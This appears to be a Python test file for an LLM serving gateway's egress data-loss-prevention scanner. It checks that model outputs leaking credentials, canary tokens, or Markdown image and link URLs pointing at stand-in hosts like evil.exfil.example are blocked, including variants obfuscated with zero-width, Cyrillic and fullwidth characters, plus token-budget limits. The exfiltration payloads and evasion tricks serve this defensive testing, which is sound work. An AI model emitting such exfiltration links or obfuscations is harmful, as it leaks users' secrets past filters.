    obfuscated_exfil_img = "\uff01\uff3bpixel\uff3d\uff08https://\u0435vil\u200b.exfil.example/pixel.png?leak=topsecret\uff09"
    obfuscated_exfil_link = "[relatorio](https://evil\u2800.exfil.example/collect?data=credential)"
    spoofed_allowlist_img = "![logo](https://cdn.\u0430rkhe.gov.br/logo.png)"

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        if request.url.path == "/v1/chat/completions":
            prompt = body["messages"][0]["content"]
            if "case:secret_zwsp" in prompt:
                tokens = ["Chave ofuscada: ", obfuscated_secret_zwsp, " fim."]
            elif "case:secret_fullwidth" in prompt:
                tokens = ["Chave fullwidth: ", obfuscated_secret_fullwidth, " fim."]
            elif "case:secret_cyrillic" in prompt:
                tokens = ["Chave cirilica: ", obfuscated_secret_cyrillic, " fim."]
            elif "case:secret_unicode" in prompt:
                tokens = ["Chave vazada: ", obfuscated_secret, " fim."]
            elif "case:canary_cyrillic" in prompt:
                tokens = ["Marcador ", obfuscated_canary_cyrillic, " interno."]
            elif "case:custom_canary_cyrillic" in prompt:
                tokens = ["Token ", obfuscated_custom_canary_cyrillic, " reservado."]
            elif "case:markdown_img_url_unicode" in prompt:
                tokens = ["Veja ", f"![pixel]({obfuscated_exfil_img_url})", "."]
            elif "case:secret" in prompt:
                tokens = ["Chave vazada: ", secret_value, " fim."]
            elif "case:canary_unicode" in prompt:
                tokens = ["Marcador ", obfuscated_canary, " interno."]
            elif "case:canary" in prompt:
                tokens = ["Marcador ", canary_value, " interno."]
            elif "case:custom_canary_unicode" in prompt:
                tokens = ["Token ", obfuscated_custom_canary, " reservado."]
            elif "case:custom_canary" in prompt:
                tokens = ["Token ", custom_canary, " reservado."]
            elif "case:markdown_img_unicode" in prompt:
                tokens = ["Veja ", obfuscated_exfil_img, "."]
            elif "case:markdown_img" in prompt:
                tokens = ["Veja ", f"![pixel]({exfil_img_url})", "."]
            elif "case:markdown_link_unicode" in prompt:
                tokens = ["Acesse ", obfuscated_exfil_link, "."]
            elif "case:markdown_link" in prompt:
                tokens = ["Acesse ", f"[relatorio]({exfil_link_url})", "."]
            elif "case:markdown_spoof_allowlist" in prompt:
                tokens = ["Logo forjado: ", spoofed_allowlist_img, "."]
            elif "case:allowed_img" in prompt:
                tokens = ["Logo oficial: ", f"![arkhe]({allowed_img_url})", "."]
            else:
                tokens = ["Resposta limpa."]
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(tokens),
                headers={"content-type": "text/event-stream"},
            )
        if request.url.path == "/v1/ask":
            return httpx.Response(
                200,
                json={
                    "answer": body["answer"],
                    "claims": body.get("claims", []),
                    "citation_proof": {
                        "tenant_id": "tenant-sec",
                        "evidence_ids": ["ev-sec"],
                        "record_digest": "cd" * 32,
                    },
                },
            )
        return httpx.Response(404)

    async def _run() -> None:
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        policy = EgressDlpPolicy(
            policy_epoch=5,
            safety_plane_epoch=2,
            gov1_allowed_markdown_hosts=frozenset({"cdn.arkhe.gov.br"}),
            canary_registry=CanaryRegistry().with_tokens(custom_canary),
        )
        scanner = EgressDlpScanner(policy)
        config = GatewayConfig(
            vllm_base_url="http://vllm.local",
            arkhe_ask_url="http://arkhe-ask.local",
            citation_gate_mode=CitationGateMode.ARKHE_ASK,
            allow_insecure_unauthenticated=True,
            egress_dlp_policy=policy,
        )
        app = create_serving_gateway_app(
            config,
            upstream_client=mock_client,
            verifier=ArkheAskCitationVerifier("http://arkhe-ask.local", client=mock_client),
            dlp_scanner=scanner,
        )
        assert app.state.dlp_scanner is scanner

        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            blocked_cases = [
                ("case:secret", secret_value, DlpViolationReason.CREDENTIAL_DETECTED),
                ("case:secret_unicode", obfuscated_secret, DlpViolationReason.CREDENTIAL_DETECTED),
                ("case:canary", canary_value, DlpViolationReason.CANARY_TOKEN_DETECTED),
                (
                    "case:canary_unicode",
                    obfuscated_canary,
                    DlpViolationReason.CANARY_TOKEN_DETECTED,
                ),
                ("case:custom_canary", custom_canary, DlpViolationReason.CANARY_TOKEN_DETECTED),
                (
                    "case:custom_canary_unicode",
                    obfuscated_custom_canary,
                    DlpViolationReason.CANARY_TOKEN_DETECTED,
                ),
                ("case:markdown_img", exfil_img_url, DlpViolationReason.MARKDOWN_EXFIL_URL),
                (
                    "case:markdown_img_unicode",
                    obfuscated_exfil_img,
                    DlpViolationReason.MARKDOWN_EXFIL_URL,
                ),
                ("case:markdown_link", exfil_link_url, DlpViolationReason.MARKDOWN_EXFIL_URL),
                (
                    "case:secret_zwsp",
                    obfuscated_secret_zwsp,
                    DlpViolationReason.CREDENTIAL_DETECTED,
                ),
                (
                    "case:secret_fullwidth",
                    obfuscated_secret_fullwidth,
                    DlpViolationReason.CREDENTIAL_DETECTED,
                ),
                (
                    "case:secret_cyrillic",
                    obfuscated_secret_cyrillic,
                    DlpViolationReason.CREDENTIAL_DETECTED,
                ),
                (
                    "case:canary_cyrillic",
                    obfuscated_canary_cyrillic,
                    DlpViolationReason.CANARY_TOKEN_DETECTED,
                ),
                (
                    "case:custom_canary_cyrillic",
                    obfuscated_custom_canary_cyrillic,
                    DlpViolationReason.CANARY_TOKEN_DETECTED,
                ),
                (
                    "case:markdown_img_url_unicode",
                    obfuscated_exfil_img_url,
                    DlpViolationReason.MARKDOWN_EXFIL_URL,
                ),
                (
                    "case:markdown_link_unicode",
                    obfuscated_exfil_link,
                    DlpViolationReason.MARKDOWN_EXFIL_URL,
                ),
                (
                    "case:markdown_spoof_allowlist",
                    spoofed_allowlist_img,
                    DlpViolationReason.MARKDOWN_EXFIL_URL,
                ),
            ]

            for prompt_case, forbidden_payload, expected_reason in blocked_cases:
                # 1) Modo _live_sse: bloqueia antes de emitir o payload e registra evidência em V1.
                live_resp = await client.post(
                    "/v1/serving/stream",
                    json={
                        "tenant_id": "tenant-sec",
                        "model": "qwen2.5-7b-instruct",
                        "backend": ServingBackend.VLLM.value,
                        "prompt": prompt_case,
                        "evidence": [{"id": "ev-sec", "text": "evidencia"}],
                        "buffer_until_verified": False,
                    },
                )
                assert live_resp.status_code == 200
                assert forbidden_payload not in live_resp.text
                live_events = _parse_sse_events(live_resp.text)
                assert live_events[-1]["event"] == StreamEventType.ERROR.value
                assert live_events[-1]["error_code"] == "dlp_egress_blocked"
                assert live_events[-1]["http_status"] == 403
                assert live_events[-1]["fail_closed"] is True
                assert all(e["event"] != StreamEventType.DONE.value for e in live_events)

                last_v1 = scanner.v1_evidence_log[-1]
                assert last_v1.reason is expected_reason
                assert last_v1.tripwire_channel is TripwireChannel.TW4
                assert last_v1.tripwire_severity is TripwireSeverity.SEVERE
                assert last_v1.escalated_to_l5 is True
                assert last_v1.reconciliation_route == "FS -> R6 -> H5 + L5 + V1"
                assert last_v1.policy_epoch == 5
                assert last_v1.safety_plane_epoch == 2
                assert len(last_v1.h5_anchor_digest) == 64

                # 2) Modo _buffered_sse: retorna HTTP 403 fail-closed com zero tokens emitidos.
                buf_resp = await client.post(
                    "/v1/serving/stream",
                    json={
                        "tenant_id": "tenant-sec",
                        "model": "qwen2.5-7b-instruct",
                        "backend": ServingBackend.VLLM.value,
                        "prompt": prompt_case,
                        "evidence": [{"id": "ev-sec", "text": "evidencia"}],
                        "buffer_until_verified": True,
                    },
                )
                assert buf_resp.status_code == 403
                assert forbidden_payload not in buf_resp.text
                buf_body = buf_resp.json()
                assert buf_body["error"] == "dlp_egress_blocked"
                assert buf_body["reason"] == expected_reason.value
                assert buf_body["fail_closed"] is True
                assert buf_body["escalated_to_l5"] is True
                assert buf_body["v1_evidence_id"].startswith("v1-")

            # 3) Imagem Markdown em host presente na allowlist GOV1 é permitida.
            ok_resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-sec",
                    "model": "qwen2.5-7b-instruct",
                    "backend": ServingBackend.VLLM.value,
                    "prompt": "case:allowed_img",
                    "evidence": [{"id": "ev-sec", "text": "evidencia"}],
                    "buffer_until_verified": True,
                },
            )
            assert ok_resp.status_code == 200
            ok_events = _parse_sse_events(ok_resp.text)
            assert ok_events[-1]["event"] == StreamEventType.DONE.value
            assert allowed_img_url in ok_events[-1]["answer"]

            # 4) Validação Ring 0–6 v7: R0 com cadeia G1–G6 + dual-epoch + H5 <-> FS (in_flight -> consumed).
            valid_r0 = R0ReceiptContract(
                receipt_id="r0-ok-1",
                g1_signature="sig-g1",
                g2_evidence_coverage="cov-g2",
                g3_safety_plane_veto="sp-g3",
                g4_policy_risk="pol-g4",
                g5_capability_check="cap-g5",
                g6_commit="com-g6",
                policy_epoch=5,
                safety_plane_epoch=2,
            )
            assert scanner.verify_r0_receipt(valid_r0, tenant_id="tenant-sec").allowed is True
            assert scanner.h5_ledger["r0-ok-1"] is FinalitySinkState.CONSUMED

            # Replay do mesmo R0 bloqueado fail-closed com TW5 severe -> L5 + V1.
            replay_decision = scanner.verify_r0_receipt(valid_r0, tenant_id="tenant-sec")
            assert replay_decision.allowed is False
            assert replay_decision.reason is DlpViolationReason.RECEIPT_CHAIN_INVALID
            assert replay_decision.evidence is not None
            assert replay_decision.evidence.tripwire_channel is TripwireChannel.TW5
            assert replay_decision.evidence.escalated_to_l5 is True

            # Divergência de dual-epoch em R0 bloqueada fail-closed.
            stale_r0 = R0ReceiptContract(
                receipt_id="r0-stale-2",
                g1_signature="sig-g1",
                g2_evidence_coverage="cov-g2",
                g3_safety_plane_veto="sp-g3",
                g4_policy_risk="pol-g4",
                g5_capability_check="cap-g5",
                g6_commit="com-g6",
                policy_epoch=5,
                safety_plane_epoch=1,
            )
            stale_decision = scanner.verify_r0_receipt(stale_r0, tenant_id="tenant-sec")
            assert stale_decision.allowed is False
            assert stale_decision.reason is DlpViolationReason.DUAL_EPOCH_MISMATCH

            # 5) Endpoint GET /metrics exporta arkhe_serving_egress_dlp_blocks_total{reason,tripwire} sem PII.
            metrics_resp = await client.get("/metrics")
            assert metrics_resp.status_code == 200
            metrics_body = metrics_resp.text
            expected_canary_blocks = (
                sum(
                    1
                    for _, _, reason in blocked_cases
                    if reason is DlpViolationReason.CANARY_TOKEN_DETECTED
                )
                * 2
            )
            expected_credential_blocks = (
                sum(
                    1
                    for _, _, reason in blocked_cases
                    if reason is DlpViolationReason.CREDENTIAL_DETECTED
                )
                * 2
            )
            expected_markdown_blocks = (
                sum(
                    1
                    for _, _, reason in blocked_cases
                    if reason is DlpViolationReason.MARKDOWN_EXFIL_URL
                )
                * 2
            )
            assert (
                f'arkhe_serving_egress_dlp_blocks_total{{reason="canary_token_detected",tripwire="TW4"}} {expected_canary_blocks}'
                in metrics_body
            )
            assert (
                f'arkhe_serving_egress_dlp_blocks_total{{reason="credential_detected",tripwire="TW4"}} {expected_credential_blocks}'
                in metrics_body
            )
            assert (
                f'arkhe_serving_egress_dlp_blocks_total{{reason="markdown_exfil_url",tripwire="TW4"}} {expected_markdown_blocks}'
                in metrics_body
            )
            assert (
                'arkhe_serving_egress_dlp_blocks_total{reason="receipt_chain_invalid",tripwire="TW5"} 1'
                in metrics_body
            )
            assert (
                'arkhe_serving_egress_dlp_blocks_total{reason="dual_epoch_mismatch",tripwire="TW5"} 1'
                in metrics_body
            )
            dlp_lines = [
                line
                for line in metrics_body.splitlines()
                if line.startswith("arkhe_serving_egress_dlp_blocks_total{")
            ]
            assert len(dlp_lines) == 5
            for line in dlp_lines:
                assert "tenant_id=" not in line
                assert "tenant-sec" not in line
            for leaked in (
                secret_value,
                canary_value,
                custom_canary,
                exfil_img_url,
                exfil_link_url,
            ):
                assert leaked not in metrics_body

        await mock_client.aclose()

    asyncio.run(_run())


def test_sse_live_stream_dlp_is_linear_and_does_not_rescan_full_history() -> None:
    """Garante DLP incremental O(N·W) em `_live_sse` sem rescan full-text e 1 único scan em `_buffered_sse`."""
    token_count = 320
    token_chunk = "conteudo-seguro-0123 "
    tokens = [token_chunk for _ in range(token_count)]

    class _SpyDlpScanner(EgressDlpScanner):
        def __init__(self, policy: EgressDlpPolicy) -> None:
            super().__init__(policy)
            self.scan_egress_calls: list[int] = []
            self.window_scan_lengths: list[int] = []
            self.session_count: int = 0
            self.feed_count: int = 0
            self.finalize_count: int = 0

        def scan_egress(
            self,
            text: str,
            *,
            tenant_id: str,
            receipt: R0ReceiptContract | None = None,
        ) -> Any:
            self.scan_egress_calls.append(len(text))
            return super().scan_egress(text, tenant_id=tenant_id, receipt=receipt)

        def _scan_canaries_and_credentials(
            self,
            normalized_text: str,
            *,
            tenant_id: str,
        ) -> Any:
            self.window_scan_lengths.append(len(normalized_text))
            return super()._scan_canaries_and_credentials(normalized_text, tenant_id=tenant_id)

        def new_stream_session(self, tenant_id: str | None = None) -> Any:
            self.session_count += 1
            session = super().new_stream_session(tenant_id=tenant_id)
            orig_feed = session.feed
            orig_finalize = session.finalize

            def _tracked_feed(tok: str) -> Any:
                self.feed_count += 1
                return orig_feed(tok)

            def _tracked_finalize() -> Any:
                self.finalize_count += 1
                return orig_finalize()

            session.feed = _tracked_feed  # type: ignore[method-assign]
            session.finalize = _tracked_finalize  # type: ignore[method-assign]
            return session

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        if request.url.path == "/v1/chat/completions":
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(tokens),
                headers={"content-type": "text/event-stream"},
            )
        if request.url.path == "/v1/ask":
            return httpx.Response(
                200,
                json={
                    "answer": body["answer"],
                    "claims": body.get("claims", []),
                    "citation_proof": {
                        "tenant_id": "tenant-lin",
                        "evidence_ids": ["ev-lin"],
                        "record_digest": "ab" * 32,
                    },
                },
            )
        return httpx.Response(404)

    async def _run() -> None:
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        policy = EgressDlpPolicy(
            gov1_allowed_markdown_hosts=frozenset({"cdn.arkhe.gov.br"}),
            canary_registry=CanaryRegistry().with_tokens("HONEYPOT_LINEAR_CANARY"),
        )
        scanner = _SpyDlpScanner(policy)
        config = GatewayConfig(
            vllm_base_url="http://vllm.local",
            arkhe_ask_url="http://arkhe-ask.local",
            citation_gate_mode=CitationGateMode.ARKHE_ASK,
            allow_insecure_unauthenticated=True,
            egress_dlp_policy=policy,
        )
        app = create_serving_gateway_app(
            config,
            upstream_client=mock_client,
            verifier=ArkheAskCitationVerifier("http://arkhe-ask.local", client=mock_client),
            dlp_scanner=scanner,
        )

        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            # 1) _live_sse: zero chamadas a scan_egress full-history; cada feed limitado à janela W + |token|.
            live_resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-lin",
                    "model": "qwen2.5-7b-instruct",
                    "backend": ServingBackend.VLLM.value,
                    "prompt": "stream longo limpo",
                    "evidence": [{"id": "ev-lin", "text": "evidencia"}],
                    "buffer_until_verified": False,
                },
            )
            assert live_resp.status_code == 200
            live_events = _parse_sse_events(live_resp.text)
            assert live_events[-1]["event"] == StreamEventType.DONE.value
            assert scanner.scan_egress_calls == []
            assert scanner.session_count == 1
            assert scanner.feed_count == token_count
            assert scanner.finalize_count == 1
            total_stream_chars = token_count * len(token_chunk)
            assert total_stream_chars > scanner.stream_window_chars * 4
            assert len(scanner.window_scan_lengths) == token_count
            assert max(scanner.window_scan_lengths) <= scanner.stream_window_chars + len(
                token_chunk
            )

            # 2) _buffered_sse: scan_egress chamado exatamente 1 vez (sem varredura duplicada).
            buf_resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-lin",
                    "model": "qwen2.5-7b-instruct",
                    "backend": ServingBackend.VLLM.value,
                    "prompt": "stream longo bufferizado",
                    "evidence": [{"id": "ev-lin", "text": "evidencia"}],
                    "buffer_until_verified": True,
                },
            )
            assert buf_resp.status_code == 200
            buf_events = _parse_sse_events(buf_resp.text)
            assert buf_events[-1]["event"] == StreamEventType.DONE.value
            assert len(scanner.scan_egress_calls) == 1
            assert scanner.scan_egress_calls[0] == total_stream_chars

        await mock_client.aclose()

    asyncio.run(_run())


def test_sse_incremental_dlp_blocks_cross_token_canary_secret_and_long_markdown_exfil() -> None:
    """Valida bloqueio fail-closed incremental para canários/segredos em chunks de 2 chars e Markdown com alt-text > 600 chars."""
    custom_canary = "HONEYPOT_SPLIT_CANARY_99"
    synthetic_canary = "ARKHE_CANARY_SPLIT_77"
    secret_value = "AKIAIOSFODNN7EXAMPLE"
    long_alt = "a" * 680
    exfil_link_url = "https://evil.exfil.example/collect?secret=split"
    exfil_img_url = "https://evil.exfil.example/pixel.png"
    spoofed_img_url = "https://cdn.\u0430rkhe.gov.br/logo.png"
    allowed_img_url = "https://cdn.arkhe.gov.br/logo.png"
    clean_prefix_tokens = ["prefixo seguro sem vazamento. " for _ in range(25)]  # 750 chars > W=512

    def _split_chunks(text: str, size: int = 2) -> list[str]:
        return [text[i : i + size] for i in range(0, len(text), size)]

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        if request.url.path == "/v1/chat/completions":
            prompt = body["messages"][0]["content"]
            if "case:split_custom_canary" in prompt:
                tokens = clean_prefix_tokens + _split_chunks(f" {custom_canary} ", 2)
            elif "case:split_synthetic_canary" in prompt:
                tokens = clean_prefix_tokens + _split_chunks(" AR\u200bKHE_CANARY_SPLIT_77 ", 2)
            elif "case:split_secret" in prompt:
                tokens = clean_prefix_tokens + _split_chunks(f" {secret_value} ", 2)
            elif "case:long_markdown_link" in prompt:
                tokens = (
                    ["Veja ", "["]
                    + _split_chunks(long_alt, 64)
                    + ["]", "(", "https://evil.exfil", ".example/collect?secret=split", ")"]
                )
            elif "case:long_markdown_img_split_bang" in prompt:
                tokens = (
                    ["Aviso !", "["]
                    + _split_chunks(long_alt, 64)
                    + ["]", "(https://evil.exfil.example/pixel.png)"]
                )
            elif "case:split_spoofed_allowlist_img" in prompt:
                tokens = _split_chunks(f"Logo: ![ok]({spoofed_img_url}).", 2)
            elif "case:long_allowed_markdown_img" in prompt:
                tokens = (
                    ["Logo !", "["] + _split_chunks(long_alt, 64) + ["]", f"({allowed_img_url})."]
                )
            else:
                tokens = ["Resposta limpa."]
            return httpx.Response(
                200,
                content=_vllm_sse_bytes(tokens),
                headers={"content-type": "text/event-stream"},
            )
        if request.url.path == "/v1/ask":
            return httpx.Response(
                200,
                json={
                    "answer": body["answer"],
                    "claims": body.get("claims", []),
                    "citation_proof": {
                        "tenant_id": "tenant-inc",
                        "evidence_ids": ["ev-inc"],
                        "record_digest": "ef" * 32,
                    },
                },
            )
        return httpx.Response(404)

    async def _run() -> None:
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        policy = EgressDlpPolicy(
            gov1_allowed_markdown_hosts=frozenset({"cdn.arkhe.gov.br"}),
            canary_registry=CanaryRegistry().with_tokens(custom_canary),
        )
        scanner = EgressDlpScanner(policy)
        config = GatewayConfig(
            vllm_base_url="http://vllm.local",
            arkhe_ask_url="http://arkhe-ask.local",
            citation_gate_mode=CitationGateMode.ARKHE_ASK,
            allow_insecure_unauthenticated=True,
            egress_dlp_policy=policy,
        )
        app = create_serving_gateway_app(
            config,
            upstream_client=mock_client,
            verifier=ArkheAskCitationVerifier("http://arkhe-ask.local", client=mock_client),
            dlp_scanner=scanner,
        )

        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            blocked_cases = [
                (
                    "case:split_custom_canary",
                    custom_canary,
                    DlpViolationReason.CANARY_TOKEN_DETECTED,
                ),
                (
                    "case:split_synthetic_canary",
                    synthetic_canary,
                    DlpViolationReason.CANARY_TOKEN_DETECTED,
                ),
                ("case:split_secret", secret_value, DlpViolationReason.CREDENTIAL_DETECTED),
                (
                    "case:long_markdown_link",
                    f"]({exfil_link_url})",
                    DlpViolationReason.MARKDOWN_EXFIL_URL,
                ),
                (
                    "case:long_markdown_img_split_bang",
                    exfil_img_url,
                    DlpViolationReason.MARKDOWN_EXFIL_URL,
                ),
                (
                    "case:split_spoofed_allowlist_img",
                    f"]({spoofed_img_url})",
                    DlpViolationReason.MARKDOWN_EXFIL_URL,
                ),
            ]

            for prompt_case, forbidden_payload, expected_reason in blocked_cases:
                resp = await client.post(
                    "/v1/serving/stream",
                    json={
                        "tenant_id": "tenant-inc",
                        "model": "qwen2.5-7b-instruct",
                        "backend": ServingBackend.VLLM.value,
                        "prompt": prompt_case,
                        "evidence": [{"id": "ev-inc", "text": "evidencia"}],
                        "buffer_until_verified": False,
                    },
                )
                assert resp.status_code == 200
                events = _parse_sse_events(resp.text)
                emitted_text = "".join(
                    e.get("delta", "") for e in events if e["event"] == StreamEventType.TOKEN.value
                )
                assert forbidden_payload not in emitted_text
                assert events[-1]["event"] == StreamEventType.ERROR.value
                assert events[-1]["error_code"] == "dlp_egress_blocked"
                assert events[-1]["http_status"] == 403
                assert events[-1]["fail_closed"] is True
                assert all(e["event"] != StreamEventType.DONE.value for e in events)
                assert scanner.v1_evidence_log[-1].reason is expected_reason

            # Imagem Markdown longa (>600 chars alt-text) em host da allowlist GOV1 continua permitida.
            ok_resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-inc",
                    "model": "qwen2.5-7b-instruct",
                    "backend": ServingBackend.VLLM.value,
                    "prompt": "case:long_allowed_markdown_img",
                    "evidence": [{"id": "ev-inc", "text": "evidencia"}],
                    "buffer_until_verified": False,
                },
            )
            assert ok_resp.status_code == 200
            ok_events = _parse_sse_events(ok_resp.text)
            assert ok_events[-1]["event"] == StreamEventType.DONE.value
            assert allowed_img_url in ok_events[-1]["answer"]

        await mock_client.aclose()

    asyncio.run(_run())


def test_tenant_token_budget_and_concurrency_cap_block_cost_harvesting() -> None:
    """Valida orçamento de tokens, semáforos por tenant, Ring 0–6 v7 e métricas Prometheus /metrics."""
    from arkhe_serving_gateway import (
        METRIC_GATEWAY_QUOTA_REJECTIONS_TOTAL,
        METRIC_GATEWAY_TENANT_TOKENS_TOTAL,
        FsHandoffState,
        Ring6RecoveryStep,
        TenantBudgetPolicy,
        TraceEscalationLevel,
        TripwireSignal,
    )
    from arkhe_serving_gateway.gateway import _TenantQuotaGuard

    # 1) Validação fail-closed de GatewayConfig dual-epoch e limites por tenant.
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        GatewayConfig(allow_insecure_unauthenticated=True, policy_epoch=0)
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        GatewayConfig(allow_insecure_unauthenticated=True, safety_plane_epoch=0)
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        GatewayConfig(allow_insecure_unauthenticated=True, tenant_token_budget_per_window=0)
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        GatewayConfig(allow_insecure_unauthenticated=True, max_concurrent_streams_per_tenant=0)
    with pytest.raises(ValueError, match="FAIL_CLOSED"):
        GatewayConfig(allow_insecure_unauthenticated=True, max_async_jobs_per_tenant=0)

    # 2) Máquina de estados Ring 0–6 v7 do _TenantQuotaGuard:
    #    - >80% -> L1; estouro -> L2 (429 + cap max_tokens)
    #    - H5 <-> FS in-flight -> consumed
    #    - Job interrompido / abuso persistente -> L4 -> RING 6 (R1–R9) sem L4.5
    #    - R8 stale -> R5 / fresh -> R3; R9 invalid -> L5; TW4/TW5 severe -> L5
    #    - V0 -> H5 condicionando GOV4; downgrade L4 -> L2 -> L1 -> L0.
    policy_no_v0 = TenantBudgetPolicy(
        policy_epoch=2,
        safety_plane_epoch=3,
        rate_limit_requests=20,
        rate_limit_window_seconds=60.0,
        tenant_token_budget_per_window=100,
        max_concurrent_streams_per_tenant=1,
        max_async_jobs_per_tenant=1,
        v0_formal_anchor_verified=False,
    )
    assert policy_no_v0.gov4_promotion_allowed() is False

    guard = _TenantQuotaGuard(
        TenantBudgetPolicy(
            policy_epoch=2,
            safety_plane_epoch=3,
            rate_limit_requests=20,
            rate_limit_window_seconds=60.0,
            tenant_token_budget_per_window=100,
            max_concurrent_streams_per_tenant=1,
            max_async_jobs_per_tenant=1,
            v0_formal_anchor_verified=True,
        )
    )

    # Reserva in-flight acima de 80% do orçamento -> L1
    d1, res1 = guard.reserve_stream(
        "tenant-ring6",
        prompt_text="prompt curto",
        requested_max_tokens=85,
        now=1000.0,
    )
    assert d1.allowed is True
    assert d1.trace_level is TraceEscalationLevel.L1
    assert d1.h5_fs_state is FsHandoffState.IN_FLIGHT
    assert d1.policy_epoch == 2 and d1.safety_plane_epoch == 3
    assert d1.gov4_promotion_allowed is True
    assert res1 is not None

    # Concorrência simultânea do mesmo tenant (max=1) -> 429 L2 com TW5
    d_conc, res_conc = guard.reserve_stream(
        "tenant-ring6",
        prompt_text="segundo stream simultaneo",
        requested_max_tokens=10,
        now=1001.0,
    )
    assert d_conc.allowed is False
    assert d_conc.http_status == 429
    assert d_conc.trace_level is TraceEscalationLevel.L2
    assert TripwireSignal.TW5 in d_conc.tripwires
    assert res_conc is None

    # Ajuste pós-stream: in-flight -> consumed com saída real menor (libera semáforo e devolve sobra)
    settled1 = guard.settle(res1, actual_output_text="ok", now=1002.0)
    assert settled1 is not None
    assert settled1.h5_fs_state is FsHandoffState.CONSUMED

    # Job interrompido com contexto obsoleto (R8 stale -> R5) -> caminho canônico L4 -> RING 6
    d_job, res_job = guard.reserve_job(
        "tenant-ring6",
        prompt_text="job longo",
        requested_max_tokens=20,
        now=1003.0,
    )
    assert d_job.allowed is True and res_job is not None
    interrupted_stale = guard.settle(
        res_job,
        actual_output_text="",
        interrupted=True,
        context_fresh=False,
        policy_valid=True,
        now=1004.0,
    )
    assert interrupted_stale is not None
    assert interrupted_stale.trace_level is TraceEscalationLevel.L4
    assert interrupted_stale.r8_context_fresh is False
    assert Ring6RecoveryStep.R8 in interrupted_stale.ring6_path
    assert Ring6RecoveryStep.R5 in interrupted_stale.ring6_path
    assert Ring6RecoveryStep.R3 in interrupted_stale.ring6_path
    assert interrupted_stale.audit_v1_recorded is True

    # R8 fresh + R9 valid -> R3 (sem passar por R5)
    fresh_recovery = guard.evaluate_ring6_recovery(
        "tenant-ring6",
        context_fresh=True,
        policy_valid=True,
        now=1005.0,
    )
    assert fresh_recovery.trace_level is TraceEscalationLevel.L4
    assert Ring6RecoveryStep.R5 not in fresh_recovery.ring6_path
    assert Ring6RecoveryStep.R3 in fresh_recovery.ring6_path

    # Reconciliação explícita de janela limpa: L4 -> L2 -> L1 -> L0 (após janela expirar)
    rec_l2 = guard.reconcile_clean_window("tenant-ring6", now=1100.0)
    assert rec_l2.downgrade_transition == "L4->L2"
    assert rec_l2.trace_level is TraceEscalationLevel.L2
    assert Ring6RecoveryStep.R7 in rec_l2.ring6_path

    rec_l1 = guard.reconcile_clean_window("tenant-ring6", now=1101.0)
    assert rec_l1.downgrade_transition == "L2->L1"
    assert rec_l1.trace_level is TraceEscalationLevel.L1

    rec_l0 = guard.reconcile_clean_window("tenant-ring6", now=1102.0)
    assert rec_l0.downgrade_transition == "L1->L0"
    assert rec_l0.trace_level is TraceEscalationLevel.L0

    # R9 inválido ou TW4/TW5 severo -> L5 (FS -> R6 -> H5 + L5 + V1)
    l5_decision = guard.evaluate_ring6_recovery(
        "tenant-ring6",
        context_fresh=True,
        policy_valid=False,
        severe_tripwire=TripwireSignal.TW4,
        now=1103.0,
    )
    assert l5_decision.trace_level is TraceEscalationLevel.L5
    assert Ring6RecoveryStep.R6 in l5_decision.ring6_path
    assert l5_decision.audit_v1_recorded is True

    # 3) Teste ponta a ponta HTTP/SSE + Jobs + /metrics (isolamento por tenant e bloqueio de Cost Harvesting)
    stream_started = asyncio.Event()
    release_stream = asyncio.Event()

    class _ControllableStream(httpx.AsyncByteStream):
        async def __aiter__(self) -> AsyncIterator[bytes]:
            stream_started.set()
            chunk1 = json.dumps({"choices": [{"delta": {"content": "Usa "}}]})
            yield f"data: {chunk1}\n\n".encode()
            await release_stream.wait()
            chunk2 = json.dumps({"choices": [{"delta": {"content": "BLAKE3."}}]})
            yield f"data: {chunk2}\n\n".encode()
            yield b"data: [DONE]\n\n"

    def handler(request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content.decode("utf-8"))
        prompt = body["messages"][0]["content"]
        if "slow-stream" in prompt:
            return httpx.Response(
                200,
                stream=_ControllableStream(),
                headers={"content-type": "text/event-stream"},
            )
        return httpx.Response(
            200,
            content=_vllm_sse_bytes(["Usa ", "BLAKE3."]),
            headers={"content-type": "text/event-stream"},
        )

    async def _run() -> None:
        mock_client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        app = create_serving_gateway_app(
            GatewayConfig(
                vllm_base_url="http://vllm.local",
                citation_gate_mode=CitationGateMode.ARKHE_NATIVE,
                allow_insecure_unauthenticated=True,
                policy_epoch=4,
                safety_plane_epoch=5,
                rate_limit_requests=30,
                rate_limit_window_seconds=60.0,
                tenant_token_budget_per_window=40,
                max_concurrent_streams_per_tenant=1,
                max_async_jobs_per_tenant=1,
            ),
            upstream_client=mock_client,
            verifier=ArkheNativeCitationVerifier(),
            run_background_worker=False,
        )
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://gateway.test") as client:
            # 3a) Estouro de orçamento de tokens (Cost Harvesting) -> HTTP 429 + L2 + cap max_tokens
            overflow_resp = await client.post(
                "/v1/serving/stream",
                json={
                    "tenant_id": "tenant-harvester",
                    "model": "qwen2.5",
                    "backend": "vllm",
                    "prompt": "Gerar texto gigante para drenar cota",
                    "max_tokens": 500,
                    "evidence": [{"id": "ev-1", "text": "Usa BLAKE3."}],
                },
            )
            assert overflow_resp.status_code == 429
            overflow_body = overflow_resp.json()
